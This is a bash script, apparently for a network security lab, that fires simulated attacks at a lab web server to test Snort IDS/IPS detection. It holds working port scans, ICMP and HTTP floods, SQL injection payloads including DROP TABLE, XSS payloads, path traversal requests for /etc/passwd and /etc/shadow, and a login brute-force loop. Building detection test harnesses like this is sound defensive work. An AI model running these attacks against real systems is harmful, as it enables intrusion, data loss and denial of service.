#!/bin/bash
# ============================================================
#  ATTACK SIMULATION SCRIPT
#  Triggers Snort IDS/IPS alerts for testing detection
#
#  ⚠️  FOR LAB USE ONLY — Do NOT run outside lab environment
# ============================================================

TARGET_WEB="192.168.20.10"
TARGET_URL="http://192.168.20.10"
GATEWAY="192.168.10.10"

RED='\033[0;31m'; YEL='\033[1;33m'; GRN='\033[0;32m'
CYN='\033[0;36m'; RST='\033[0m'; BLD='\033[1m'

log()    { echo -e "${CYN}[$(date '+%H:%M:%S')]${RST} $*"; }
attack() { echo -e "${RED}[ATTACK]${RST} $*"; }
result() { echo -e "${GRN}[RESULT]${RST} $*"; }
warn()   { echo -e "${YEL}[WARN]${RST}   $*"; }

banner() {
    echo -e "\n${RED}${BLD}"
    echo "  ╔═══════════════════════════════════════════╗"
    echo "  ║  $1"
    echo "  ╚═══════════════════════════════════════════╝${RST}"
}

# ─────────────────────────────────────────────────────────────
#  ATTACK 1: Nmap Port Scan (triggers Scan rules)
# ─────────────────────────────────────────────────────────────
test_port_scan() {
    banner "ATTACK 1: Nmap Port Scan"
    attack "Running Nmap SYN scan on $TARGET_WEB..."
    nmap -sS -T4 -p 22,80,443,3306,8888 "$TARGET_WEB" 2>&1
    sleep 1

    attack "Running Nmap NULL scan..."
    nmap -sN -T3 -p 1-1000 "$TARGET_WEB" 2>&1
    sleep 1

    attack "Running Nmap FIN scan..."
    nmap -sF -T3 -p 1-100 "$TARGET_WEB" 2>&1
    sleep 1

    attack "Running Nmap XMAS scan..."
    nmap -sX -T3 -p 1-100 "$TARGET_WEB" 2>&1
    sleep 1

    attack "Running Nmap OS detection..."
    nmap -O --max-os-tries 1 "$TARGET_WEB" 2>&1 | head -20
    result "Port scan complete — check Snort alerts!"
}

# ─────────────────────────────────────────────────────────────
#  ATTACK 2: ICMP Flood (triggers DoS rules)
# ─────────────────────────────────────────────────────────────
test_icmp_flood() {
    banner "ATTACK 2: ICMP Flood (10s)"
    attack "Sending ICMP flood to $TARGET_WEB..."
    ping -f -c 200 "$TARGET_WEB" 2>&1 | tail -3
    sleep 1
    attack "Sending oversized ICMP (potential tunnel)..."
    ping -s 1000 -c 10 "$TARGET_WEB" 2>&1 | tail -3
    result "ICMP flood complete"
}

# ─────────────────────────────────────────────────────────────
#  ATTACK 3: SQL Injection (triggers SQLi rules)
# ─────────────────────────────────────────────────────────────
test_sql_injection() {
    banner "ATTACK 3: SQL Injection"
    local PAYLOADS=(
        "' OR 1=1--"
        "' UNION SELECT 1,2,3--"
        "' DROP TABLE users--"
        "1; WAITFOR DELAY '0:0:5'--"
        "' OR SLEEP(5)--"
        "admin' --"
        "' OR '1'='1"
        "1' UNION SELECT NULL,NULL,NULL--"
        "'; INSERT INTO users VALUES('hack','hack','hack','user')--"
        "' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects))--"
    )

    for PAYLOAD in "${PAYLOADS[@]}"; do
        attack "SQLi payload: $PAYLOAD"
        curl -s -o /dev/null -m 5 \
            --data-urlencode "username=$PAYLOAD" \
            --data-urlencode "password=test" \
            "$TARGET_URL/login.php" &
        sleep 0.3
    done

    attack "SQLi in URL parameter..."
    curl -s -o /dev/null -m 5 "$TARGET_URL/index.php?id=1%20UNION%20SELECT%201,2,3--" &
    curl -s -o /dev/null -m 5 "$TARGET_URL/index.php?id=1+AND+1=1" &
    curl -s -o /dev/null -m 5 "$TARGET_URL/products.php?id=1%27%20OR%20%271%27%3D%271" &

    # Simulate SQLMap User-Agent
    attack "Simulating SQLMap User-Agent..."
    curl -s -o /dev/null -m 5 \
        -H "User-Agent: sqlmap/1.7.8#stable (https://sqlmap.org)" \
        "$TARGET_URL/" &

    wait
    result "SQL injection tests complete"
}

# ─────────────────────────────────────────────────────────────
#  ATTACK 4: XSS (triggers XSS rules)
# ─────────────────────────────────────────────────────────────
test_xss() {
    banner "ATTACK 4: Cross-Site Scripting (XSS)"
    local XSS_PAYLOADS=(
        "<script>alert(1)</script>"
        "<img src=x onerror=alert(1)>"
        "javascript:alert(document.cookie)"
        "<svg onload=alert(1)>"
        "'\"><script>alert('xss')</script>"
        "<body onload=alert(1)>"
    )

    for PAYLOAD in "${XSS_PAYLOADS[@]}"; do
        attack "XSS payload: $PAYLOAD"
        curl -s -o /dev/null -m 5 \
            "$TARGET_URL/search.php?q=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$PAYLOAD'))")" &
        sleep 0.2
    done
    wait
    result "XSS tests complete"
}

# ─────────────────────────────────────────────────────────────
#  ATTACK 5: Path Traversal / LFI
# ─────────────────────────────────────────────────────────────
test_lfi() {
    banner "ATTACK 5: Path Traversal / LFI"
    local PATHS=(
        "/../../../etc/passwd"
        "/../../etc/shadow"
        "/../../../../../etc/passwd"
        "/../../../proc/self/environ"
        "/../../../var/log/auth.log"
        "/../../../windows/system32/cmd.exe"
        "/%2e%2e/%2e%2e/etc/passwd"
    )

    for PATH_PAYLOAD in "${PATHS[@]}"; do
        attack "Path traversal: $PATH_PAYLOAD"
        curl -s -o /dev/null -m 5 "$TARGET_URL/index.php?file=$PATH_PAYLOAD" &
        sleep 0.3
    done
    wait
    result "LFI/Path traversal tests complete"
}

# ─────────────────────────────────────────────────────────────
#  ATTACK 6: Brute Force Login
# ─────────────────────────────────────────────────────────────
test_brute_force() {
    banner "ATTACK 6: HTTP Login Brute Force"
    local PASSWORDS=("pass123" "admin" "password" "123456" "admin123" "letmein" "qwerty" "abc123" "monkey" "master")

    attack "Brute forcing login page..."
    for PASS in "${PASSWORDS[@]}"; do
        attack "Trying: admin / $PASS"
        curl -s -o /dev/null -m 5 \
            -d "username=admin&password=$PASS&csrf_token=fake" \
            -X POST "$TARGET_URL/login.php" &
        sleep 0.5
    done

    attack "Simulating rapid-fire brute force (20 requests)..."
    for i in $(seq 1 20); do
        curl -s -o /dev/null -m 3 \
            -d "username=admin&password=wrong$i&csrf_token=fake" \
            -X POST "$TARGET_URL/login.php" &
    done
    wait
    result "Brute force simulation complete"
}

# ─────────────────────────────────────────────────────────────
#  ATTACK 7: HTTP DoS / Flood
# ─────────────────────────────────────────────────────────────
test_http_flood() {
    banner "ATTACK 7: HTTP Flood (5s)"
    attack "Sending rapid HTTP GET requests..."
    END=$((SECONDS + 5))
    COUNT=0
    while [ $SECONDS -lt $END ]; do
        curl -s -o /dev/null -m 2 "$TARGET_URL/" &
        COUNT=$((COUNT+1))
        [ $((COUNT % 20)) -eq 0 ] && sleep 0.1
    done
    wait
    result "HTTP flood complete — $COUNT requests sent"
}

# ─────────────────────────────────────────────────────────────
#  ATTACK 8: Scanner simulation (Nikto, etc.)
# ─────────────────────────────────────────────────────────────
test_scanner() {
    banner "ATTACK 8: Web Scanner Simulation"
    attack "Simulating Nikto scanner..."
    curl -s -o /dev/null -m 5 \
        -H "User-Agent: Mozilla/4.75 (Nikto/2.1.6)" \
        "$TARGET_URL/" &

    attack "Simulating Acunetix..."
    curl -s -o /dev/null -m 5 \
        -H "User-Agent: Mozilla/5.0 (acunetix-product)" \
        "$TARGET_URL/" &

    attack "Simulating Burp Suite..."
    curl -s -o /dev/null -m 5 \
        -H "User-Agent: Mozilla/5.0 BurpSuite" \
        "$TARGET_URL/" &

    wait
    result "Scanner simulation complete"
}

# ─────────────────────────────────────────────────────────────
#  MAIN MENU
# ─────────────────────────────────────────────────────────────
echo -e "${RED}${BLD}"
echo "  ╔════════════════════════════════════════════════════╗"
echo "  ║     SNORT IDS/IPS ATTACK SIMULATOR                 ║"
echo "  ║     Network Security Lab — Container 3             ║"
echo "  ║     Target: $TARGET_URL                    ║"
echo "  ╚════════════════════════════════════════════════════╝${RST}"
echo ""
echo "  1) Port Scan (Nmap)"
echo "  2) ICMP Flood"
echo "  3) SQL Injection"
echo "  4) XSS Attacks"
echo "  5) Path Traversal / LFI"
echo "  6) Brute Force Login"
echo "  7) HTTP DoS Flood"
echo "  8) Scanner Simulation"
echo "  9) Run ALL attacks"
echo "  0) Exit"
echo ""
read -rp "Select attack [1-9,0]: " CHOICE

case "$CHOICE" in
    1) test_port_scan    ;;
    2) test_icmp_flood   ;;
    3) test_sql_injection ;;
    4) test_xss          ;;
    5) test_lfi          ;;
    6) test_brute_force  ;;
    7) test_http_flood   ;;
    8) test_scanner      ;;
    9)
        warn "Running ALL attacks in sequence..."
        test_port_scan
        sleep 2
        test_icmp_flood
        sleep 2
        test_sql_injection
        sleep 2
        test_xss
        sleep 2
        test_lfi
        sleep 2
        test_brute_force
        sleep 2
        test_http_flood
        sleep 2
        test_scanner
        echo -e "\n${GRN}${BLD}All attacks complete! Check Snort dashboard at http://$GATEWAY:8888${RST}"
        ;;
    0) exit 0 ;;
    *) warn "Invalid choice" ;;
esac
